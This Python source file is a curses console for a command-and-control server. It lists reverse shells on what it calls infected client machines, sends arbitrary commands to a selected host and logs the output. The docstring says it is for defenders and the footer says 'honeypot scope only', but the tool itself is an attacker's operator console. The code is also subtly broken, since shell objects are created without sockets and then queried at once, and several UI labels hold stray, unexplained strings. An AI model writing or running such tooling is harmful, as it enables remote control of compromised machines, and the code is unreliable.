#!/usr/bin/env python3
"""
Terminal User Interface for Remote Control of Infected Client Machines

This TUI allows defenders to:
- List active reverse shell connections (IP, hostname, OS, connection time, duration)
- Select a shell to interact with
- Send commands to selected shell
- View command output in real-time
- Disconnect / close shells
- Auto-refresh shell list every 2 seconds
"""

import curses
import json
import os
import sys
import time
import socket
from collections import deque
from datetime import datetime
from pathlib import Path

# Configuration
C2_HOST = os.environ.get('C2_TUI_HOST', '127.0.0.1')  # connect locally; listen side uses 0.0.0.0
C2_PORT = int(os.environ.get('C2_PORT', '4444'))
REFRESH_MS = 2000  # Refresh shell list every 2 seconds
LOG_DIR = Path(__file__).parent / "logs" / "shells"
LOG_DIR.mkdir(parents=True, exist_ok=True)
COMMAND_LOG_PATH = LOG_DIR / "command_log.jsonl"

# Initialize command log
def init_command_log():
    if not COMMAND_LOG_PATH.exists():
        with open(COMMAND_LOG_PATH, 'w') as f:
            pass

# Initialize TUI components
class ShellConnection:
    def __init__(self, ip, socket, connected_at):
        self.ip = ip
        self.socket = socket
        self.connected_at = connected_at
        self.duration = 0
        self.hostname = "unknown"
        self.os = "unknown"
        self.is_connected = True
        self.buffer = ""
        self.last_activity = connected_at
        self.info = self.fetch_system_info()
    
    def fetch_system_info(self):
        """Fetch system information from the shell"""
        try:
            # Send sysinfo command to get system details
            self.send_command("sysinfo")
            time.sleep(0.5)  # Allow time for response
            
            # Parse the JSON response
            response = ""
            while True:
                try:
                    data = self.socket.recv(65535).decode()
                    if not data:
                        break
                    response += data
                    if response.endswith('}'):
                        break
                except:
                    break
            
            try:
                info = json.loads(response.strip())
                return {
                    'hostname': info.get('hostname', 'unknown'),
                    'os': info.get('os_type', 'unknown'),
                    'user': info.get('user', 'unknown')
                }
            except:
                return {'hostname': 'unknown', 'os': 'unknown', 'user': 'unknown'}
                
        except Exception:
            return {'hostname': 'unknown', 'os': 'unknown', 'user': 'unknown'}
    
    def send_command(self, command):
        """Send command to shell and return response"""
        try:
            if not self.is_connected:
                return "Connection closed"
            
            # Add newline if not present
            if not command.endswith('\n'):
                command += '\n'
                
            self.socket.sendall(command.encode())
            self.last_activity = time.time()
            
            # Read response
            response = ""
            timeout = time.time() + 5  # 5 second timeout
            while time.time() < timeout:
                try:
                    data = self.socket.recv(65535).decode()
                    if not data:
                        break
                    response += data
                    if response.endswith('\n') or response.endswith('}'):
                        break
                except:
                    break
                    
            return response.strip()
        except Exception as e:
            self.is_connected = False
            return f"Error: {str(e)}"
    
    def update_duration(self):
        """Update connection duration"""
        self.duration = int(time.time() - self.connected_at)
    
    def disconnect(self):
        """Close the connection"""
        self.is_connected = False
        try:
            self.socket.close()
        except:
            pass

class TUI:
    def __init__(self):
        self.connections = {}  # ip -> ShellConnection
        self.selected_shell = None
        self.refresh_timer = 0
        self.refresh_interval = REFRESH_MS
        self.running = True
        self.command_history = []
        self.command_input = ""
        self.log_file = open(COMMAND_LOG_PATH, 'a')
        
        # Initialize socket connection to C2
        self.c2_socket = None
        self.connect_to_c2()
    
    def connect_to_c2(self):
        """Connect to C2 listener"""
        try:
            # Wait a moment for C2 to be ready
            time.sleep(3)
            self.c2_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.c2_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.c2_socket.connect((C2_HOST, C2_PORT))
            print(f"Connected to C2 listener on {C2_HOST}:{C2_PORT}")
        except Exception as e:
            print(f"Failed to connect to C2: {e}")
            self.running = False
    
    def fetch_shells(self):
        """Fetch active shell connections"""
        if not self.c2_socket:
            return
            
        try:
            # Send a registration message to C2
            self.c2_socket.sendall(b"TUI_CONNECTED\n")
            
            # Receive shell connections
            shells_data = b""
            timeout = time.time() + 10
            while time.time() < timeout:
                try:
                    data = self.c2_socket.recv(65535)
                    if not data:
                        break
                    shells_data += data
                    if b"\n" in shells_data:
                        break
                except:
                    break
            
            # Parse shell data
            if shells_data:
                lines = shells_data.decode().split('\n')
                # Clear existing connections
                self.connections.clear()
                
                for line in lines:
                    line = line.strip()
                    if not line:
                        continue
                        
                    # Expecting format: "IP:PORT - HOSTNAME (OS) [DURATION]"
                    # Or we might need to parse JSON if C2 sends structured data
                    parts = line.split(' - ')
                    if len(parts) >= 2:
                        ip_port = parts[0].split(':')
                        if len(ip_port) == 2:
                            ip = ip_port[0]
                            port = int(ip_port[1])
                            
                            # Get shell info
                            shell_conn = self.connections.get(ip)
                            if shell_conn and shell_conn.is_connected:
                                shell_conn.update_duration()
                                self.connections[ip] = shell_conn
                            else:
                                # New connection
                                shell_conn = ShellConnection(
                                    ip=ip,
                                    socket=None,  # Will be set when commands are sent
                                    connected_at=time.time()
                                )
                                self.connections[ip] = shell_conn
                
        except Exception as e:
            print(f"Error fetching shells: {e}")
    
    def refresh_data(self):
        """Refresh shell connections"""
        self.fetch_shells()
        self.refresh_timer = time.time()
    
    def draw_border(self, win, y, x, width, height, label=""):
        """Draw a bordered window"""
        win.box()
        if label:
            win.addstr(y, x, f" {label} ", curses.A_REVERSE)
    
    def draw_shell_list(self, win):
        """Draw the shell list panel"""
        self.draw_border(win, 0, 0, win.getmaxyx()[1]//2 - 1, win.getmaxyx()[0]-2, "Active Shells | app 8443,3001-3005,8080,9080")
        
        y = 1
        x = 1
        max_y, max_x = win.getmaxyx()[0]-2, win.getmaxyx()[1]//2 - 2
        
        # Header
        win.addstr(y, x, f"{'#':<4} {'IP':<15} {'Hostname':<20} {'OS':<10} {'Duration':<10} {'Status':<8}")
        y += 1
        
        # Shell entries
        shells = list(self.connections.items())
        shells.sort(key=lambda x: x[1].duration, reverse=True)
        
        for i, (ip, shell) in enumerate(shells[:max_y-2]):
            y = 2 + i
            status = "Active" if shell.is_connected else "Disconnected"
            color = curses.color_pair(2) if shell.is_connected else curses.color_pair(1)
            
            win.addstr(y, x, f"{i+1:<4} {ip:<15} {shell.info['hostname']:<20} {shell.info['os'][:10]:<10} {shell.duration:<10} {status:<8}", color)
            
            # Highlight selected shell
            if self.selected_shell == ip:
                win.addstr(y, x, ">>> ", curses.A_REVERSE)
        
        # Footer
        y += 1
        win.addstr(y, x, " Tab: Switch | Enter: Execute | k: Kill | 1-9: Select | r: Refresh | q: Quit | honeypot scope only; game/voice never filtered ", curses.A_DIM)
    
    def draw_command_output(self, win):
        """Draw the command output panel"""
        self.draw_border(win, 0, win.getmaxyx()[1]//2, win.getmaxyx()[0]-2, win.getmaxyx()[1]//2 - 1, "Command Output")
        
        y = 1
        x = 1
        max_y, max_x = win.getmaxyx()[0]-2, win.getmaxyx()[1]//2 - 1
        
        # Command history (last 10 commands)
        history_start = max(0, len(self.command_history) - max_y + 2)
        for i in range(history_start, len(self.command_history)):
            if y >= max_y - 2:
                break
            cmd = self.command_history[i]
            win.addstr(y, x, f"{i+1}. {cmd}", curses.A_NORMAL if i == len(self.command_history)-1 else curses.A_DIM)
            y += 1
        
        # Current command
        if self.command_input:
            win.addstr(y, x, f"> {self.command_input}", curses.A_BOLD)
    
    def draw_input_bar(self, win):
        """Draw the input bar"""
        win.addstr(win.getmaxyx()[0]-1, 0, " " * win.getmaxyx()[1])
        win.addstr(win.getmaxyx()[0]-1, 2, "Command: ", curses.A_REVERSE)
        win.addstr(win.getmaxyx()[0]-1, 10, self.command_input)
    
    def draw_status(self, win):
        """Draw status information"""
        y = win.getmaxyx()[0] - 2
        x = 2
        connected = self.c2_socket is not None
        status = f"Connected: {'yes' if connected else 'no'}"
        win.addstr(y, x, status, curses.A_REVERSE)
        
        x += 30
        shells_count = len(self.connections)
        win.addstr(y, x, f"Shells: {shells_count}", curses.A_REVERSE)
        
        x += 20
        if self.selected_shell:
            x += 15
            win.addstr(y, x, f"Selected: {self.selected_shell}", curses.A_REVERSE)
    
    def handle_keypress(self, key):
        """Handle keyboard input"""
        if key in (ord('q'), ord('Q'), 27):  # Quit
            self.quit()
        elif key == ord('\t'):  # Tab
            # Switch between panels (not implemented in this simple UI)
            pass
        elif key == curses.KEY_ENTER or key == 10:  # Execute command
            if self.command_input.strip():
                self.execute_command()
        elif key == ord('k'):  # Kill shell
            if self.selected_shell:
                self.kill_shell()
        elif key in (49, 50, 51, 52, 53, 54, 55, 56, 57):  # 1-9 keys
            self.select_shell_by_number(key - 48)
        elif key == ord('r'):  # Refresh
            self.refresh_data()
        elif key == ord('q'):  # Quit (already handled above)
            pass
        else:
            # Handle command input
            if key == 127:  # Backspace
                self.command_input = self.command_input[:-1]
            elif key == 9:  # Tab (for input)
                pass
            else:
                char = chr(key)
                if char.isprintable():
                    self.command_input += char
    
    def selected_connection(self):
        """Return the ShellConnection for the current selection, or None."""
        if not self.selected_shell:
            return None
        return self.connections.get(self.selected_shell)

    def execute_command(self):
        """Execute the current command on the selected shell"""
        shell = self.selected_connection()
        if not shell or not shell.is_connected:
            self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] ERROR: No active shell selected")
            return
            
        ip = shell.ip
        command = self.command_input.strip()
        self.command_history.append(command)
        self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] EXEC[{ip}]: {command}")
        
        try:
            response = shell.send_command(command)
            self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] RESP[{ip}]: {response}")
        except Exception as e:
            self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] ERROR: {str(e)}")
        
        self.command_input = ""
    
    def kill_shell(self):
        """Kill the selected shell connection"""
        shell = self.selected_connection()
        if not shell:
            return
            
        ip = shell.ip
        self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] KILLING shell from {ip}")
        
        try:
            shell.disconnect()
            self.connections.pop(ip, None)
            self.selected_shell = None
            self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] Shell {ip} disconnected")
        except Exception as e:
            self.add_log(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] ERROR killing shell: {str(e)}")
    
    def select_shell_by_number(self, num):
        """Select shell by number (1-9)"""
        shells = list(self.connections.items())
        if 1 <= num <= len(shells):
            ip, shell = shells[num-1]
            self.selected_shell = ip
    
    def add_log(self, message):
        """Add message to command log"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        self.add_command_log(f"{timestamp} {message}")
        self.log_file.flush()
    
    def add_command_log(self, line):
        """Add line to command log file"""
        with open(COMMAND_LOG_PATH, 'a') as f:
            f.write(line + '\n')
    
    def add_shell_log(self, message):
        """Add shell connection information to log"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        self.add_command_log(f"[SHELL] {message}")
    
    def quit(self):
        """Quit the TUI"""
        self.running = False
        if self.c2_socket:
            self.c2_socket.close()
        if self.log_file:
            self.log_file.close()
        curses.endwin()
        sys.exit(0)
    
    def run(self):
        """Main TUI loop"""
        curses.wrapper(self._main_loop)
    
    def _main_loop(self, stdscr):
        """Main TUI loop"""
        curses.curs_set(0)  # Hide cursor
        curses.start_color()
        curses.use_default_colors()
        curses.init_pair(1, curses.COLOR_RED, -1)    # Error/Disconnected
        curses.init_pair(2, curses.COLOR_GREEN, -1)  # Active
        curses.init_pair(3, curses.COLOR_YELLOW, -1) # Warning
        curses.init_pair(4, curses.COLOR_CYAN, -1)   # Info
        
        while self.running:
            self.refresh_data()
            
            # Refresh timer
            if time.time() - self.refresh_timer > self.refresh_interval/1000:
                self.refresh_data()
            
            # Draw UI
            self.draw_status(stdscr)
            self.draw_shell_list(stdscr)
            self.draw_command_output(stdscr)
            self.draw_input_bar(stdscr)
            stdscr.refresh()
            
            # Get input
            key = stdscr.getch()
            self.handle_keypress(key)
            
            # Handle shell disconnections
            for ip, shell in list(self.connections.items()):
                if shell.is_connected:
                    shell.update_duration()
                else:
                    # Clean up disconnected shells
                    if ip in self.connections:
                        del self.connections[ip]
            
            time.sleep(0.1)  # Small delay to prevent CPU hogging

def main():
    """Main entry point"""
    init_command_log()
    tui = TUI()
    try:
        tui.run()
    except KeyboardInterrupt:
        tui.quit()

if __name__ == "__main__":
    main()